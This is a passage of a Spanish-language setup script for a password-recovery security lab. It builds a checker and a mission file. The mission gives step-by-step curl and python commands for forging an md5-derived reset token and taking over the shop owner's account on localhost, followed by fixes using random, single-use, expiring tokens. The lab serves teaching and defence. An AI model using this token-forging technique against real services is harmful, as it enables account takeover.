    else: mal(f"El enlace legítimo no funcionó (código {s}): no rompas la recuperación real")
    s, c, h = pedir(op, "/nueva-clave", {"token": tok, "clave": "Otra_9"})
    if s == 400 or "ya se usó" in c or "no sirve" in c: ok("El token es de un solo uso: no se puede reutilizar")
    else: mal("El token se pudo usar dos veces: márcalo como usado al cambiar la contraseña")
PY
cat > "$LAB/mision.txt" <<TXT
Laboratorio 4.4 · Recuperación de contraseña

La tienda tiene "Olvidé mi contraseña". Al pedirlo, envía un enlace con un token. El problema: el token
se calcula del nombre de usuario (md5), así que es reproducible.

ATAQUE (secuestrar la cuenta del dueño, usuario: don_chepe)
  1. Dispara el envío del enlace del dueño (crea su token en el servidor):
        curl -s -d 'correo=chepe@colmado.test' http://localhost:8080/recuperar
  2. Reproduce su token (no necesitas su correo, solo su usuario):
        T=\$(python3 -c "import hashlib; print(hashlib.md5(b'don_chepe').hexdigest()[:12])")
  3. Ponle una contraseña que tú sepas y entra como él:
        curl -s -d "token=\$T&clave=Mia123" http://localhost:8080/nueva-clave
     Entra en el navegador como don_chepe / Mia123 y copia la flag de su panel.

DEFENSA (en ~/labs/4-4/tienda/app.py)
  4. El token debe ser al azar: secrets.token_urlsafe(32). Nada de datos del usuario.
  5. De un solo uso (ya está 'usada') y que caduque (revisa 'creada', p. ej. 15 min).
  6. tienda reiniciar  &&  comprobar-4-4
TXT
del_alumno "$CASA/labs"
ok "Laboratorio 4.4 listo"
info "Empieza con: cat ~/labs/4-4/mision.txt"
